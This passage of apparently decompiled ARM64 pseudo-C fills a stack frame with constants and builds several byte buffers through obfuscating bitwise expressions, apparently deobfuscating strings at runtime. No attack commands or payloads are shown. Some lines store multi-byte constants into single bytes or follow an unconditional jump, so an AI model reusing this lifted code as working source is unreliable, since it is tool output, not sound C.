    *(uint64_t *)(frame + 0x864) = 0x2c8;  /* 0x1013d9e14 */
    *(uint64_t *)(frame + 0x858) = 0x101fa5fd0;  /* 0x1013d9e28 */
    *(uint64_t *)(frame + 0x848) = 0x101fa5fe0;  /* 0x1013d9e2c */
    *(uint64_t *)(frame + 0x838) = 0x101fa2ae0;  /* 0x1013d9e30 */
    *(uint64_t *)(frame + 0x834) = 0x2d1;  /* 0x1013d9e34 */
    *(uint64_t *)(frame + 0x828) = 0x101fa5ff0;  /* 0x1013d9e40 */
    *(uint64_t *)(frame + 0x818) = 0x101fa2ae0;  /* 0x1013d9e44 */
    *(uint64_t *)(frame + 0x814) = 0x2d4;  /* 0x1013d9e4c */
    *(uint64_t *)(frame + 0x808) = 0x101fa6000;  /* 0x1013d9e58 */
    *(uint64_t *)(frame + 0x7f8) = 0x101fa2ae0;  /* 0x1013d9e5c */
    *(uint64_t *)(frame + 0x7f4) = 0x2ce;  /* 0x1013d9e64 */
    *(uint64_t *)(frame + 0x7e8) = 0x101fa6010;  /* 0x1013d9e70 */
    *(uint64_t *)(frame + 0x7d8) = 0x101fa6020;  /* 0x1013d9e7c */
    *(uint64_t *)(frame + 0x7c8) = 0x101fa2ae0;  /* 0x1013d9e80 */
    *(uint64_t *)(frame + 0x7c4) = 0x2d1;  /* 0x1013d9e84 */
    *(uint64_t *)(frame + 0x7b8) = 0x101fa6030;  /* 0x1013d9e90 */
    *(uint64_t *)(frame + 0x7a8) = 0x101fa6040;  /* 0x1013d9e9c */
    *(uint64_t *)(frame + 0x798) = 0x101fa6050;  /* 0x1013d9ea8 */
    *(uint64_t *)(frame + 0x788) = 0x101fa6060;  /* 0x1013d9eb4 */
    *(uint64_t *)(frame + 0x778) = 0x101fa2ae0;  /* 0x1013d9eb8 */
    *(uint64_t *)(frame + 0x774) = 0x33d;  /* 0x1013d9ebc */
    *(uint64_t *)(frame + 0x768) = 0x101fa6070;  /* 0x1013d9ec8 */
    *(uint64_t *)(frame + 0x758) = 0x101fa2ae0;  /* 0x1013d9ecc */
    *(uint64_t *)(frame + 0x754) = 0x2d8;  /* 0x1013d9ed4 */
    *(uint64_t *)(frame + 0x748) = 0x101fa2ae0;  /* 0x1013d9ed8 */
    *(uint64_t *)(frame + 0x744) = 0x2d9;  /* 0x1013d9ee8 */
    *(uint64_t *)(frame + 0x738) = 0x101fa6080;  /* 0x1013d9eec */
    *(uint64_t *)(frame + 0x728) = 0x101fa6090;  /* 0x1013d9ef8 */
    *(uint64_t *)(frame + 0x718) = 0x101fa2ae0;  /* 0x1013d9efc */
    *(uint64_t *)(frame + 0x714) = 0x2eb;  /* 0x1013d9f04 */
    *(uint64_t *)(frame + 0x708) = 0x101fa60a0;  /* 0x1013d9f18 */
    *(uint64_t *)(frame + 0x6f8) = 0x101fa60b0;  /* 0x1013d9f1c */
    *(uint64_t *)(frame + 0x6e8) = 0x101fa2ae0;  /* 0x1013d9f20 */
    *(uint64_t *)(frame + 0x6e4) = 0x2df;  /* 0x1013d9f30 */
    *(uint64_t *)(frame + 0x6d8) = 0x101fa60c0;  /* 0x1013d9f34 */
    *(uint64_t *)(frame + 0x6c8) = 0x101fa60d0;  /* 0x1013d9f48 */
    *(uint64_t *)(frame + 0x6b8) = 0x101fa60e0;  /* 0x1013d9f4c */
    *(uint64_t *)(frame + 0x6a8) = 0x101fa60f0;  /* 0x1013d9f60 */
    *(uint64_t *)(frame + 0x698) = 0x101fa6100;  /* 0x1013d9f64 */
    *(uint64_t *)(frame + 0x688) = 0x101fa6110;  /* 0x1013d9f78 */
    *(uint64_t *)(frame + 0x678) = 0x101fa6120;  /* 0x1013d9f7c */
    *(uint64_t *)(frame + 0x668) = 0x101fa6130;  /* 0x1013d9f88 */
    *(uint64_t *)(frame + 0x658) = 0x101fa2ae0;  /* 0x1013d9f8c */
    *(uint64_t *)(frame + 0x654) = 0x2e8;  /* 0x1013d9f94 */
    *(uint64_t *)(frame + 0x648) = 0x101fa6140;  /* 0x1013d9fa0 */
    *(uint64_t *)(frame + 0x638) = 0x101fa2ae0;  /* 0x1013d9fa4 */
    *(uint64_t *)(frame + 0x634) = 0x2ec;  /* 0x1013d9fac */
    *(uint64_t *)(frame + 0x628) = 0x101fa6150;  /* 0x1013d9fc0 */
    *(uint64_t *)(frame + 0x618) = 0x101fa6160;  /* 0x1013d9fc4 */
    *(uint64_t *)(frame + 0x608) = 0x101fa6170;  /* 0x1013d9fd8 */
    *(uint64_t *)(frame + 0x5f8) = 0x101fa6180;  /* 0x1013d9fdc */
    *(uint64_t *)(frame + 0x5e8) = 0x101fa2ae0;  /* 0x1013d9fe0 */
    *(uint64_t *)(frame + 0x5e4) = 0x2ef;  /* 0x1013d9ff0 */
    *(uint64_t *)(frame + 0x5d8) = 0x101fa6190;  /* 0x1013d9ff4 */
    *(uint64_t *)(frame + 0x5c8) = 0x101fa61a0;  /* 0x1013da008 */
    *(uint64_t *)(frame + 0x5b8) = 0x101fa61b0;  /* 0x1013da00c */
    *(uint64_t *)(frame + 0x5a8) = 0x101fa61c0;  /* 0x1013da020 */
    *(uint64_t *)(frame + 0x598) = 0x101fa61d0;  /* 0x1013da024 */
    *(uint64_t *)(frame + 0x588) = 0x101fa2ae0;  /* 0x1013da028 */
    *(uint64_t *)(frame + 0x584) = 0x33d;  /* 0x1013da02c */
    *(uint64_t *)(frame + 0x578) = 0x101fa61e0;  /* 0x1013da038 */
    *(uint64_t *)(frame + 0x568) = 0x101fa61f0;  /* 0x1013da044 */
    *(uint64_t *)(frame + 0x558) = 0x101fa2ae0;  /* 0x1013da048 */
    *(uint64_t *)(frame + 0x554) = 0x2f8;  /* 0x1013da050 */
    *(uint64_t *)(frame + 0x548) = 0x101fa2ae0;  /* 0x1013da054 */
    *(uint64_t *)(frame + 0x544) = 0x2f9;  /* 0x1013da05c */
    *(uint64_t *)(frame + 0x538) = 0x101fa6200;  /* 0x1013da068 */
    *(uint64_t *)(frame + 0x528) = 0x101fa2ae0;  /* 0x1013da06c */
    *(uint64_t *)(frame + 0x524) = 0x2fb;  /* 0x1013da074 */
    *(uint64_t *)(frame + 0x518) = 0x101fa6210;  /* 0x1013da080 */
    *(uint64_t *)(frame + 0x508) = 0x101fa6220;  /* 0x1013da08c */
    *(uint64_t *)(frame + 0x4f8) = 0x101fa2ae0;  /* 0x1013da090 */
    *(uint64_t *)(frame + 0x4f4) = 0x33c;  /* 0x1013da098 */
    *(uint64_t *)(frame + 0x4e8) = 0x101fa6230;  /* 0x1013da0a4 */
    *(uint64_t *)(frame + 0x4d8) = 0x101fa2ae0;  /* 0x1013da0a8 */
    *(uint64_t *)(frame + 0x4d4) = 0x30b;  /* 0x1013da0b0 */
    *(uint64_t *)(frame + 0x4c8) = 0x101fa6240;  /* 0x1013da0bc */
    *(uint64_t *)(frame + 0x4b8) = 0x101fa2ae0;  /* 0x1013da0c0 */
    *(uint64_t *)(frame + 0x4b4) = 0x302;  /* 0x1013da0c8 */
    *(uint64_t *)(frame + 0x4a8) = 0x101fa2ae0;  /* 0x1013da0cc */
    *(uint64_t *)(frame + 0x4a4) = 0x303;  /* 0x1013da0d4 */
    *(uint64_t *)(frame + 0x498) = 0x101fa6250;  /* 0x1013da0e0 */
    *(uint64_t *)(frame + 0x488) = 0x101fa2ae0;  /* 0x1013da0e4 */
    *(uint64_t *)(frame + 0x484) = 0x305;  /* 0x1013da0ec */
    *(uint64_t *)(frame + 0x478) = 0x101fa6260;  /* 0x1013da0f8 */
    *(uint64_t *)(frame + 0x468) = 0x101fa6270;  /* 0x1013da104 */
    *(uint64_t *)(frame + 0x458) = 0x101fa6280;  /* 0x1013da110 */
    *(uint64_t *)(frame + 0x448) = 0x101fa2ae0;  /* 0x1013da114 */
    *(uint64_t *)(frame + 0x444) = 0x30b;  /* 0x1013da118 */
    *(uint64_t *)(frame + 0x438) = 0x101fa6290;  /* 0x1013da124 */
    *(uint64_t *)(frame + 0x428) = 0x101fa2ae0;  /* 0x1013da128 */
    *(uint64_t *)(frame + 0x424) = 0x30b;  /* 0x1013da12c */
    *(uint64_t *)(frame + 0x418) = 0x101fa62a0;  /* 0x1013da138 */
    *(uint64_t *)(frame + 0x408) = 0x101fa2ae0;  /* 0x1013da13c */
    *(uint64_t *)(frame + 0x404) = 0x30d;  /* 0x1013da144 */
    *(uint64_t *)(frame + 0x3f8) = 0x101fa2ae0;  /* 0x1013da148 */
    *(uint64_t *)(frame + 0x3f4) = 0x30e;  /* 0x1013da158 */
    *(uint64_t *)(frame + 0x3e8) = 0x101fa62b0;  /* 0x1013da15c */
    *(uint64_t *)(frame + 0x3d8) = 0x101fa2ae0;  /* 0x1013da160 */
    *(uint64_t *)(frame + 0x3d4) = 0x310;  /* 0x1013da170 */
    *(uint64_t *)(frame + 0x3c8) = 0x101fa62c0;  /* 0x1013da174 */
    *(uint64_t *)(frame + 0x3b8) = 0x101fa62d0;  /* 0x1013da188 */
    *(uint64_t *)(frame + 0x3a8) = 0x101fa62e0;  /* 0x1013da18c */
    *(uint64_t *)(frame + 0x398) = 0x101fa2ae0;  /* 0x1013da190 */
    *(uint64_t *)(frame + 0x394) = 0x314;  /* 0x1013da1a0 */
    *(uint64_t *)(frame + 0x388) = 0x101fa62f0;  /* 0x1013da1a4 */
    *(uint64_t *)(frame + 0x378) = 0x101fa6300;  /* 0x1013da1b0 */
    *(uint64_t *)(frame + 0x368) = 0x101fa2ae0;  /* 0x1013da1b4 */
    *(uint64_t *)(frame + 0x364) = 0x33b;  /* 0x1013da1bc */
    *(uint64_t *)(frame + 0x358) = 0x101fa6310;  /* 0x1013da1d0 */
    *(uint64_t *)(frame + 0x348) = 0x101fa6320;  /* 0x1013da1d4 */
    *(uint64_t *)(frame + 0x338) = 0x101fa2ae0;  /* 0x1013da1d8 */
    *(uint64_t *)(frame + 0x334) = 0x33a;  /* 0x1013da1e8 */
    *(uint64_t *)(frame + 0x328) = 0x101fa6330;  /* 0x1013da1ec */
    *(uint64_t *)(frame + 0x318) = 0x101fa2ae0;  /* 0x1013da1f0 */
    *(uint64_t *)(frame + 0x314) = 0x33a;  /* 0x1013da1f4 */
    *(uint64_t *)(frame + 0x308) = 0x101fa6340;  /* 0x1013da200 */
    *(uint64_t *)(frame + 0x2f8) = 0x101fa2ae0;  /* 0x1013da204 */
    *(uint64_t *)(frame + 0x2f4) = 0x33a;  /* 0x1013da208 */
    *(uint64_t *)(frame + 0x2e8) = 0x101fa6350;  /* 0x1013da214 */
    *(uint64_t *)(frame + 0x2d8) = 0x101fa6360;  /* 0x1013da220 */
    *(uint64_t *)(frame + 0x2c8) = 0x101fa2ae0;  /* 0x1013da224 */
    *(uint64_t *)(frame + 0x2c4) = 0x339;  /* 0x1013da22c */
    *(uint64_t *)(frame + 0x2b8) = 0x101fa2ae0;  /* 0x1013da230 */
    *(uint64_t *)(frame + 0x2b4) = 0x32b;  /* 0x1013da238 */
    *(uint64_t *)(frame + 0x2a8) = 0x101fa6370;  /* 0x1013da244 */
    *(uint64_t *)(frame + 0x298) = 0x101fa2ae0;  /* 0x1013da248 */
    *(uint64_t *)(frame + 0x294) = 0x339;  /* 0x1013da24c */
    *(uint64_t *)(frame + 0x288) = 0x101fa6380;  /* 0x1013da258 */
    *(uint64_t *)(frame + 0x278) = 0x101fa2ae0;  /* 0x1013da25c */
    *(uint64_t *)(frame + 0x274) = 0x339;  /* 0x1013da260 */
    *(uint64_t *)(frame + 0x268) = 0x101fa6390;  /* 0x1013da26c */
    *(uint64_t *)(frame + 0x258) = 0x101fa2ae0;  /* 0x1013da270 */
    *(uint64_t *)(frame + 0x254) = 0x339;  /* 0x1013da274 */
    *(uint64_t *)(frame + 0x248) = 0x101fa63a0;  /* 0x1013da280 */
    *(uint64_t *)(frame + 0x238) = 0x101fa2ae0;  /* 0x1013da284 */
    *(uint64_t *)(frame + 0x234) = 0x339;  /* 0x1013da288 */
    *(uint64_t *)(frame + 0x228) = 0x101fa2ae0;  /* 0x1013da28c */
    *(uint64_t *)(frame + 0x224) = 0x32b;  /* 0x1013da290 */
    *(uint64_t *)(frame + 0x218) = 0x101fa63b0;  /* 0x1013da29c */
    *(uint64_t *)(frame + 0x208) = 0x101fa2ae0;  /* 0x1013da2a0 */
    *(uint64_t *)(frame + 0x204) = 0x339;  /* 0x1013da2a4 */
    *(uint64_t *)(frame + 0x1f8) = 0x101fa63c0;  /* 0x1013da2b0 */
    *(uint64_t *)(frame + 0x1e8) = 0x101fa63d0;  /* 0x1013da2bc */
    *(uint64_t *)(frame + 0x1d8) = 0x101fa63e0;  /* 0x1013da2c8 */
    *(uint64_t *)(frame + 0x1c8) = 0x101fa2ae0;  /* 0x1013da2cc */
    *(uint64_t *)(frame + 0x1c4) = 0x333;  /* 0x1013da2d4 */
    *(uint64_t *)(frame + 0x1b8) = 0x101fa2ae0;  /* 0x1013da2d8 */
    *(uint64_t *)(frame + 0x1b4) = 0x339;  /* 0x1013da2dc */
    *(uint64_t *)(frame + 0x1a8) = 0x101fa2ae0;  /* 0x1013da2e0 */
    *(uint64_t *)(frame + 0x1a4) = 0x333;  /* 0x1013da2e4 */
    *(uint64_t *)(frame + 0x198) = 0x101fa2ae0;  /* 0x1013da2e8 */
    *(uint64_t *)(frame + 0x194) = 0x334;  /* 0x1013da2f0 */
    *(uint64_t *)(frame + 0x188) = 0x101fa63f0;  /* 0x1013da2fc */
    *(uint64_t *)(frame + 0x178) = 0x101fa2ae0;  /* 0x1013da300 */
    *(uint64_t *)(frame + 0x174) = 0x339;  /* 0x1013da304 */
    *(uint64_t *)(frame + 0x168) = 0x101fa6400;  /* 0x1013da310 */
    *(uint64_t *)(frame + 0x158) = 0x101fa2ae0;  /* 0x1013da314 */
    *(uint64_t *)(frame + 0x154) = 0x338;  /* 0x1013da31c */
    *(uint64_t *)(frame + 0x148) = 0x101fa2ae0;  /* 0x1013da320 */
    *(uint64_t *)(frame + 0x144) = 0x339;  /* 0x1013da324 */
    *(uint64_t *)(frame + 0x138) = 0x101fa2ae0;  /* 0x1013da328 */
    *(uint64_t *)(frame + 0x134) = 0x33a;  /* 0x1013da32c */
    *(uint64_t *)(frame + 0x128) = 0x101fa2ae0;  /* 0x1013da330 */
    *(uint64_t *)(frame + 0x124) = 0x33b;  /* 0x1013da334 */
    *(uint64_t *)(frame + 0x118) = 0x101fa2ae0;  /* 0x1013da338 */
    *(uint64_t *)(frame + 0x114) = 0x33c;  /* 0x1013da33c */
    *(uint64_t *)(frame + 0x108) = 0x101fa2ae0;  /* 0x1013da340 */
    *(uint64_t *)(frame + 0x104) = 0x33d;  /* 0x1013da344 */
    *(uint64_t *)(frame + 0xf8) = 0x101fa2ae0;  /* 0x1013da348 */
    *(uint64_t *)(frame + 0xf4) = 0x33e;  /* 0x1013da34c */
    *(uint64_t *)(frame + 0xe8) = self;  /* 0x1013da350 */
    if (((*(uint32_t *)(0x102083f68)) == 0x0 ) goto L_1013da35c;  /* 0x1013da358 */
    goto L_1013dce0c;  /* 0x1013da358 */
    *(uint8_t *)(0x101fa2680) = 0x69;  /* 0x1013da378 */
    *(uint8_t *)(0x101fa2680 + 0x1) = 0x4f;  /* 0x1013da388 */
    *(uint8_t *)(0x101fa2680 + 0x2) = 0x5f;  /* 0x1013da39c */
    *(uint8_t *)(0x101fa2680 + 0x3) = 0x31;  /* 0x1013da3ac */
    *(uint8_t *)(0x101fa2680 + 0x4) = (0xba & ~ 0x8c) | 0x4;  /* 0x1013da3cc */
    *(uint8_t *)(0x101fa2680 + 0x5) = 0x13;  /* 0x1013da3ec */
    *(uint8_t *)(0x101fa2680 + 0x6) = (0x29 | ~ 0x85) & 0xd7;  /* 0x1013da40c */
    *(uint8_t *)(0x101fa2680 + 0x7) = 0x70;  /* 0x1013da41c */
    /* 0x1013da42c: bfxil w11, w10, #0, #3 */
    *(uint8_t *)(0x101fa2680 + 0x8) = 0xf8 & ~ 0x75;  /* 0x1013da434 */
    *(uint8_t *)(0x101fa2680 + 0x9) = 0x69;  /* 0x1013da440 */
    *(uint8_t *)(0x101fa2680 + 0xa) = 0x6e;  /* 0x1013da450 */
    *(uint8_t *)(0x101fa2680 + 0xb) = 0x6f;  /* 0x1013da46c */
    *(uint8_t *)(0x101fa2680 + 0xc) = 0x77;  /* 0x1013da484 */
    *(uint8_t *)(0x101fa2680 + 0xd) = 0x6f;  /* 0x1013da49c */
    *(uint8_t *)(0x101fa2680 + 0xe) = 0x61;  /* 0x1013da4a8 */
    *(uint8_t *)(0x101fa2680 + 0xf) = 0x7b;  /* 0x1013da4bc */
    *(uint8_t *)(0x101fa2680 + 0x10) = (0x42 & ~ 0x4b) | 0x9 ^ 0x6d;  /* 0x1013da4e0 */
    *(uint8_t *)(0x101fa2680 + 0x11) = 0xc2 | (0x1d & ~ 0xc2);  /* 0x1013da500 */
    *(uint8_t *)(0x101fa2680 + 0x12) = 0x75;  /* 0x1013da51c */
    *(uint8_t *)(0x101fa2680 + 0x13) = (0x72 | ~ 0xee) & 0xef;  /* 0x1013da544 */
    *(uint8_t *)(0x101fa2680 + 0x14) = 0x74;  /* 0x1013da554 */
    *(uint8_t *)(0x101fa2680 + 0x15) = 0x69;  /* 0x1013da564 */
    *(uint8_t *)(0x101fa2680 + 0x16) = 0x76;  /* 0x1013da574 */
    *(uint8_t *)(0x101fa2680 + 0x17) = 0x65;  /* 0x1013da580 */
    *(uint8_t *)(0x101fa2680 + 0x18) = 0xca;  /* 0x1013da598 */
    *(uint8_t *)(0x101fa2680 + 0x19) = (0xe6 & ~ 0x95) | 0x11;  /* 0x1013da5bc */
    *(uint8_t *)(0x101fa2680 + 0x1a) = 0x63;  /* 0x1013da5d0 */
    *(uint8_t *)(0x101fa2680 + 0x1b) = (0x8a | ~ 0x14) & 0x75;  /* 0x1013da5ec */
    *(uint8_t *)(0x101fa2680 + 0x1c) = 0x81 | (0x52 & ~ 0xc3);  /* 0x1013da60c */
    *(uint8_t *)(0x101fa2680 + 0x1d) = (0x72 & ~ 0x27) | 0x5 ^ 0x75;  /* 0x1013da624 */
    *(uint8_t *)(0x101fa2680 + 0x1e) = (0x21 | ~ 0xad) & 0xff;  /* 0x1013da640 */
    *(uint8_t *)(0x101fa2680 + 0x1f) = 0x65;  /* 0x1013da650 */
    *(uint8_t *)(0x101fa2680 + 0x20) = 0x74;  /* 0x1013da65c */
    *(uint8_t *)(0x101fa2680 + 0x21) = 0x45;  /* 0x1013da668 */
    *(uint8_t *)(0x101fa2680 + 0x22) = 0x2 | (0x85 & ~ 0x2);  /* 0x1013da68c */
    *(uint8_t *)(0x101fa2680 + 0x23) = 0x80 | (0x5d & ~ 0xc1);  /* 0x1013da6b0 */
    *(uint8_t *)(0x101fa2680 + 0x24) = (0xd1 & ~ 0xb4) | 0x24;  /* 0x1013da6cc */
    *(uint8_t *)(0x101fa2680 + 0x25) = 0x71;  /* 0x1013da6e0 */
    *(uint8_t *)(0x101fa2680 + 0x26) = 0x7c;  /* 0x1013da6f8 */
    *(uint8_t *)(0x101fa2680 + 0x27) = 0x6b;  /* 0x1013da710 */
    *(uint8_t *)(0x101fa2680 + 0x28) = 0x6f;  /* 0x1013da71c */
    *(uint8_t *)(0x101fa2680 + 0x29) = 0x7f;  /* 0x1013da734 */
    *(uint8_t *)(0x101fa2680 + 0x2a) = (0x1b & ~ 0x2e) | 0x24 ^ 0x65;  /* 0x1013da758 */
    *(uint8_t *)(0x101fa2680 + 0x2b) = 0x6f;  /* 0x1013da768 */
    *(uint8_t *)(0x101fa2680 + 0x2c) = (0xca & ~ 0xec) | 0x24 ^ 0x54;  /* 0x1013da790 */
    *(uint8_t *)(0x101fa2680 + 0x2d) = 0x65;  /* 0x1013da7ac */
    *(uint8_t *)(0x101fa2680 + 0x2e) = (0x64 & ~ 0x44) | 0x0;  /* 0x1013da7c8 */
    *(uint8_t *)(0x101fa2680 + 0x2f) = 0x66;  /* 0x1013da7d4 */
    *(uint8_t *)(0x101fa2680 + 0x30) = 0x61;  /* 0x1013da7e0 */
    *(uint8_t *)(0x101fa2680 + 0x31) = 0x78;  /* 0x1013da7f8 */
    *(uint8_t *)(0x101fa2680 + 0x32) = 0x6c;  /* 0x1013da804 */
    *(uint8_t *)(0x101fa2680 + 0x33) = 0x77;  /* 0x1013da818 */
    *(uint8_t *)(0x101fa2680 + 0x34) = 0x6d;  /* 0x1013da830 */
    *(uint8_t *)(0x101fa2680 + 0x35) = 0x20;  /* 0x1013da840 */
    *(uint8_t *)(0x101fa2680 + 0x36) = 0x74;  /* 0x1013da84c */
    *(uint8_t *)(0x101fa2680 + 0x37) = 0x94;  /* 0x1013da868 */
    *(uint8_t *)(0x101fa2680 + 0x38) = 0x7a;  /* 0x1013da880 */
    *(uint8_t *)(0x101fa2680 + 0x39) = 0xeeeeee65;  /* 0x1013da88c */
    *(uint8_t *)(0x101fa2680 + 0x3a) = (0xd2 & ~ 0xe5) | 0x25 ^ 0x56;  /* 0x1013da8b4 */
    *(uint8_t *)(0x101fa2680 + 0x3b) = 0x64;  /* 0x1013da8c4 */
    *(uint8_t *)(0x101fa2680 + 0x3c) = 0xbe;  /* 0x1013da8e0 */
    *(uint8_t *)(0x101fa2680 + 0x3d) = 0xffffff30;  /* 0x1013da8ec */
    *(uint8_t *)(0x101fa2680 + 0x3e) = 0x78;  /* 0x1013da8f8 */
    *(uint8_t *)(0x101fa2680 + 0x3f) = 0x35;  /* 0x1013da90c */
    *(uint8_t *)(0x101fa2680 + 0x40) = 0x6c;  /* 0x1013da918 */
    *(uint8_t *)(0x101fa2680 + 0x41) = (0xb1 & ~ 0xdd) | 0x4c;  /* 0x1013da934 */
    *(uint8_t *)(0x101fa2680 + 0x42) = (0x29 & ~ 0x51) | 0x50;  /* 0x1013da948 */
    *(uint8_t *)(0x101fa2680 + 0x43) = 0x0;  /* 0x1013da964 */
    *(uint8_t *)(0x101fa26f0) = 0xaf & (0x57 | ~ 0x27);  /* 0x1013da98c */
    *(uint8_t *)(0x101fa26f0 + 0x1) = 0x74;  /* 0x1013da99c */
    *(uint8_t *)(0x101fa26f0 + 0x2) = 0x80 | (0x17 & ~ 0x80);  /* 0x1013da9bc */
    *(uint8_t *)(0x101fa26f0 + 0x3) = (0xb8 & ~ 0xca) | 0x42;  /* 0x1013da9dc */
    *(uint8_t *)(0x101fa26f0 + 0x4) = 0x65;  /* 0x1013da9e8 */
    *(uint8_t *)(0x101fa26f0 + 0x5) = 0xe | (0x90 & ~ 0xe);  /* 0x1013daa08 */
    *(uint8_t *)(0x101fa26f0 + 0x6) = 0x64;  /* 0x1013daa18 */
    *(uint8_t *)(0x101fa26f0 + 0x7) = (0xac & ~ 0x62) | 0x42 ^ 0x91;  /* 0x1013daa3c */
    *(uint8_t *)(0x101fa26f0 + 0x8) = 0x63;  /* 0x1013daa4c */
    *(uint8_t *)(0x101fa26f0 + 0x9) = 0xffffff72;  /* 0x1013daa58 */
    *(uint8_t *)(0x101fa26f0 + 0xa) = 0x5a;  /* 0x1013daa74 */
    *(uint8_t *)(0x101fa26f0 + 0xb) = 0x61;  /* 0x1013daa84 */
    *(uint8_t *)(0x101fa26f0 + 0xc) = 0x74;  /* 0x1013daa94 */
    *(uint8_t *)(0x101fa26f0 + 0xd) = 0x7d;  /* 0x1013daaa8 */
    *(uint8_t *)(0x101fa26f0 + 0xe) = 0x5f;  /* 0x1013daab4 */
    *(uint8_t *)(0x101fa26f0 + 0xf) = (0xb3 & ~ 0xd0) | 0x40;  /* 0x1013daad0 */
    *(uint8_t *)(0x101fa26f0 + 0x10) = 0xbbbbbb6f;  /* 0x1013daadc */
    *(uint8_t *)(0x101fa26f0 + 0x11) = (0x72 & ~ 0xc8) | 0x88 ^ 0xd7;  /* 0x1013dab00 */
    *(uint8_t *)(0x101fa26f0 + 0x12) = 0x6d;  /* 0x1013dab10 */
    *(uint8_t *)(0x101fa26f0 + 0x13) = (0xdc & ~ 0xe7) | 0x23 ^ 0x54;  /* 0x1013dab30 */
    *(uint8_t *)(0x101fa26f0 + 0x14) = 0xffffffffffffffff;  /* 0x1013dab44 */
    *(uint8_t *)(0x101fa26f0 + 0x15) = 0xf1 & (0x2e | ~ 0x71);  /* 0x1013dab60 */
    *(uint8_t *)(0x101fa26f0 + 0x16) = 0xffffff69;  /* 0x1013dab6c */
    *(uint8_t *)(0x101fa26f0 + 0x17) = 0x6f;  /* 0x1013dab78 */
    *(uint8_t *)(0x101fa26f0 + 0x18) = 0x8 | (0xe6 & ~ 0x6a);  /* 0x1013dab90 */
    *(uint8_t *)(0x101fa26f0 + 0x19) = 0xffffffffffffffff;  /* 0x1013daba4 */
    *(uint8_t *)(0x101fa26f0 + 0x1a) = 0x36;  /* 0x1013dabb4 */
    *(uint8_t *)(0x101fa26f0 + 0x1b) = 0xf0;  /* 0x1013dabcc */
    *(uint8_t *)(0x101fa25d0) = 0x69;  /* 0x1013dabe8 */
    *(uint8_t *)(0x101fa25d0 + 0x1) = 0x6f;  /* 0x1013dac00 */
    *(uint8_t *)(0x101fa25d0 + 0x2) = 0x7b;  /* 0x1013dac18 */
    *(uint8_t *)(0x101fa25d0 + 0x3) = (0x1c & ~ 0x44) | 0x40 ^ 0x69;  /* 0x1013dac38 */
    *(uint8_t *)(0x101fa25d0 + 0x4) = 0x37;  /* 0x1013dac50 */
    *(uint8_t *)(0x101fa25d0 + 0x5) = 0x60;  /* 0x1013dac6c */
    *(uint8_t *)(0x101fa25d0 + 0x6) = 0x53;  /* 0x1013dac78 */
    *(uint8_t *)(0x101fa25d0 + 0x7) = 0x7e;  /* 0x1013dac8c */
    *(uint8_t *)(0x101fa25d0 + 0x8) = 0x72;  /* 0x1013dac9c */
    *(uint8_t *)(0x101fa25d0 + 0x9) = (0xf6 & ~ 0xc3) | 0x1 ^ 0x5c;  /* 0x1013dacbc */
    *(uint8_t *)(0x101fa25d0 + 0xa) = (0xbd & ~ 0x74) | 0x40 ^ 0xa7;  /* 0x1013dace0 */
    *(uint8_t *)(0x101fa25d0 + 0xb) = 0x55555567;  /* 0x1013dacec */
    *(uint8_t *)(0x101fa25d0 + 0xc) = 0x42;  /* 0x1013dacf8 */
    /* 0x1013dad04: bfxil w12, w11, #0, #4 */
    *(uint8_t *)(0x101fa25d0 + 0xd) = 0x9f;  /* 0x1013dad08 */
    *(uint8_t *)(0x101fa25d0 + 0xe) = 0xa6;  /* 0x1013dad20 */
    *(uint8_t *)(0x101fa25d0 + 0xf) = (0xb8 & ~ 0xf7) | 0x47 ^ 0x3d;  /* 0x1013dad3c */
    *(uint8_t *)(0x101fa25d0 + 0x10) = 0x64;  /* 0x1013dad48 */
    *(uint8_t *)(0x101fa25d0 + 0x11) = 0xde | (0x21 & ~ 0xfe);  /* 0x1013dad64 */
    *(uint8_t *)(0x101fa25d0 + 0x12) = 0xffffffffffffffe3;  /* 0x1013dad78 */
    *(uint8_t *)(0x101fa25d0 + 0x13) = 0x63;  /* 0x1013dad8c */
    *(uint8_t *)(0x101fa25d0 + 0x14) = (0x8 & ~ 0x7c) | 0x74;  /* 0x1013dada4 */
    *(uint8_t *)(0x101fa25d0 + 0x15) = 0x7d;  /* 0x1013dadbc */
    *(uint8_t *)(0x101fa25d0 + 0x16) = 0x8f;  /* 0x1013dadd8 */
    *(uint8_t *)(0x101fa25d0 + 0x17) = 0x65;  /* 0x1013dade8 */
    *(uint8_t *)(0x101fa25d0 + 0x18) = 0x2d;  /* 0x1013dadf8 */
    *(uint8_t *)(0x101fa25d0 + 0x19) = 0x73;  /* 0x1013dae0c */
    *(uint8_t *)(0x101fa25d0 + 0x1a) = 0x63;  /* 0x1013dae20 */
    *(uint8_t *)(0x101fa25d0 + 0x1b) = (0x7b & ~ 0x1a) | 0x0;  /* 0x1013dae3c */
    *(uint8_t *)(0x101fa25d0 + 0x1c) = 0x6e;  /* 0x1013dae48 */
    *(uint8_t *)(0x101fa25d0 + 0x1d) = 0x3c;  /* 0x1013dae5c */
    *(uint8_t *)(0x101fa25d0 + 0x1e) = (0xfa & ~ 0x9b) | 0x1 ^ 0x7;  /* 0x1013dae7c */
    *(uint8_t *)(0x101fa25d0 + 0x1f) = 0x7f;  /* 0x1013dae94 */
    *(uint8_t *)(0x101fa25d0 + 0x20) = 0x75;  /* 0x1013daea8 */
    *(uint8_t *)(0x101fa25d0 + 0x21) = 0x6e;  /* 0x1013daeb4 */
    *(uint8_t *)(0x101fa25d0 + 0x22) = (0xd1 & ~ 0xb5) | 0x24;  /* 0x1013daec8 */
    *(uint8_t *)(0x101fa25d0 + 0x23) = 0x20;  /* 0x1013daedc */
    *(uint8_t *)(0x101fa25d0 + 0x24) = 0xf5 & (0x1a | ~ 0x74);  /* 0x1013daf00 */
    *(uint8_t *)(0x101fa25d0 + 0x25) = 0x7f;  /* 0x1013daf14 */
    *(uint8_t *)(0x101fa25d0 + 0x26) = 0x72;  /* 0x1013daf2c */
    *(uint8_t *)(0x101fa25d0 + 0x27) = 0xaaaaaa69;  /* 0x1013daf38 */
    *(uint8_t *)(0x101fa25d0 + 0x28) = 0x6e;  /* 0x1013daf44 */
    *(uint8_t *)(0x101fa25d0 + 0x29) = 0x6a;  /* 0x1013daf54 */
    *(uint8_t *)(0x101fa25d0 + 0x2a) = (0x43 & ~ 0x28) | 0x28 ^ 0xe;  /* 0x1013daf70 */
    *(uint8_t *)(0x101fa25d0 + 0x2b) = 0x63;  /* 0x1013daf84 */
    *(uint8_t *)(0x101fa25d0 + 0x2c) = 0x74;  /* 0x1013daf94 */
    *(uint8_t *)(0x101fa25d0 + 0x2d) = 0x61;  /* 0x1013dafa4 */
    *(uint8_t *)(0x101fa25d0 + 0x2e) = 0x8d | (0x72 & ~ 0xef);  /* 0x1013dafbc */
